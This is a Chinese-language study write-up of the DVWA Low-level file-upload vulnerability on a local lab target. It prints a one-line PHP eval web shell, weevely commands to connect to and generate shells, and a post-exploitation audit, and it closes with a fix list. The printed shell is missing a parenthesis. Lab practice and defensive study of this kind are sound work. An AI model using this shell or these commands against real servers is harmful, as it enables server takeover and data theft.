# DVWA Low 级别 - 文件上传复现

## 环境
-靶场：DVWA (Docker 部署)
-地址：http://127.0.0.1:8080
-安全级别：Low

## 漏洞原理
网站的上传功能未对文件类型、后缀和内容做任何校验，直接将用户上传的文件保存到Web可访问目录。当上传的是.php等可执行脚本时，服务器会将其当作正常程序解析执行，攻击者由此获得服务器控制权限

## 复现过程

### 1.构造木马文件
本地新建`shell.php`文件，内容如下(由deepseek生成，仅限用于本地授权靶场测试)：

     <?php @eval($_POST['cmd'];?>

原理：`eval`会把POST参数`cmd`传来的字符当作.php代码运行，因此只需要通过HTTP请求发送命令即可原创操控

### 2.上传
进入DVWA左侧菜单的File Upload模块，选择刚才新建的文件上传，页面提示上传成功，并返回路径：
`../../hackable/uploads/shell.php`

### 3.验证文件落地
浏览器访问`http://(ip)/hackable/uploads/shell.php`，页面显示空白且无报错，说明文件已存在于服务器且被PHP解析

### 4.连接WebShell
使用Kali自带的weevely连接：

    weevely http://(ip)/hackable/uploads/shell.php cmd

进入`weevely>`交互界面后执行`whoami`，返回`www-data`，确认已获得服务器命令执行权限

### 5.踩坑记录
第一次使用手写的`shell.php`连接weevely时报错`Backdoor communication failed`，排查后发现是手写木马与靶机PHP7.0环境不兼容。改用weevely自带生成器重新生成木马：
```
   weevely generate cmd new_shell.php
```
### 6.配置审计(延伸)
连接成功后执行`:audit_phpconf`，发现靶机PHP配置存在多项高危项：
-`open_bassedir`未限制，可访问任意目录
-`exec`、`system`、`shell_exec`等危险函数全部可用
-`phpinfo`等信息泄露函数开放

这意味着即使后续禁用了部分函数，仍有较大绕过空间

## 危害
上传WebShell是危害最高的Web漏洞之一。攻击者可完全控制网站，篡改内容、窃取数据库、植入后门，并以该服务器为跳板攻击内网其他主机

## 修复思路
1. 严格校验文件后缀名，采用白名单机制(只允许.jpg  .png等)
2. 校验文件真实性(读取文件头魔数)，而非看后缀
3. 上传目录设置为不可执行，与Web根目录分离
4. 上传文件重命名，避免攻击者猜到路径

## 心得
这个是三个练习里走得最深的一个，从上传文件到获取服务器控制权再到了解原理。最大的收获是理解了这条攻击链的概念：上传只是一个入口，真正的危害在于后续的连接和后渗透。我后续的练习准备尝试禁用部分危险函数后绕过然后获取服务器控制权或是攻击服务器。
